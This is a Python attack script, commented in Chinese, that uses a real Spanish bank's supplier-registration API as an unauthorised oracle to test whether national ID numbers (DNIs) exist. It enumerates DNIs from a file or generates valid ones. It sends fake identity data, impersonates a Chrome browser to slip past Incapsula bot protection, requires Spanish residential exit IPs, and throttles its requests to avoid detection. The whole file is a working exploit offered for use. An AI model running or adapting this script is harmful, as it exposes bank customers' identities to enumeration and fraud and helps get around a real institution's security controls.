#!/usr/bin/env python3
# Ibercaja ebe.ibercaja.es confirming 注册接口 —— 未授权 DNI 存在性 oracle
# 判据：result=="warning"(姓名不符)=DNI 存在；result=="success"(message 为 null)=无记录
# 前置：region-ES 住宅出口 + curl_cffi impersonate=chrome + application/json
import sys, time, random, string
from curl_cffi import requests

BASE = "https://ebe.ibercaja.es"
EP = "/soporte/gestion-cliente/representacion-empresa/v1/api/confirming-proveedores/registro-usuario"
URL = BASE + EP

# 测试身份：接码邮箱 / 接码手机号，换成你自己的
TEST_EMAIL = "probe@example.com"
TEST_PHONE = "600111777"
FAKE = {"nombre": "Probe", "apellidos": "Qa Test", "genero": "Masculino"}

DNI_LETTERS = "TRWAGMYFPDXBNJZSQVHLCKE"


def dni_check(dni: str) -> bool:
    dni = dni.strip().upper()
    if len(dni) != 9 or not dni[:8].isdigit():
        return False
    return DNI_LETTERS[int(dni[:8]) % 23] == dni[8]


def probe(dni: str, timeout=25):
    body = {"dni": dni.upper().strip(), **FAKE,
            "email": TEST_EMAIL, "verificacionEmail": TEST_EMAIL,
            "telefono": TEST_PHONE}
    r = requests.post(URL, json=body, impersonate="chrome", timeout=timeout,
                      headers={"Accept": "application/json",
                               "Origin": BASE,
                               "Referer": BASE + "/"})
    txt = r.text
    if r.status_code != 200 or "_Incapsula_Resource" in txt or "Incapsula" in txt:
        return ("BLOCKED", r.status_code, txt[:200])
    try:
        j = r.json()
    except Exception:
        return ("NOT_JSON", r.status_code, txt[:200])
    resp = j.get("response") or {}
    result = resp.get("result")
    msg = j.get("message") or ""
    if result == "warning" and "no coincide" in msg:
        return ("EXISTS", r.status_code, msg)
    if result == "success" and not msg:
        return ("ABSENT", r.status_code, result)
    return ("UNKNOWN", r.status_code, txt[:200])


def gen_dni() -> str:
    n = random.randint(0, 99999999)
    return f"{n:08d}{DNI_LETTERS[n % 23]}"


if __name__ == "__main__":
    # 模式1：单点定性 —— 一个已知存在的 + 一个随机生成的（对照）
    if len(sys.argv) == 1:
        for d in ["00000000T", "44444444A"]:   # 无记录样例
            print(d, probe(d))
            time.sleep(2)
        sys.exit(0)

    # 模式2：python x.py dnis.txt  每行一个 DNI
    rate = 2.0
    with open(sys.argv[1]) as f:
        cands = [l.strip() for l in f if l.strip()]
    hit = []
    for dni in cands:
        if not dni_check(dni):
            print(f"[skip] {dni} 校验位不合法")
            continue
        st, code, info = probe(dni)
        print(f"{dni}\t{st}\t{code}\t{info}")
        if st == "EXISTS":
            hit.append(dni)
        if st == "BLOCKED":
            print("[!] 出口被封/被挑战，停止并换 ES 出口")
            break
        time.sleep(rate + random.random())
    print(f"\n[+] 存在 {len(hit)}/{len(cands)}: {','.join(hit)}")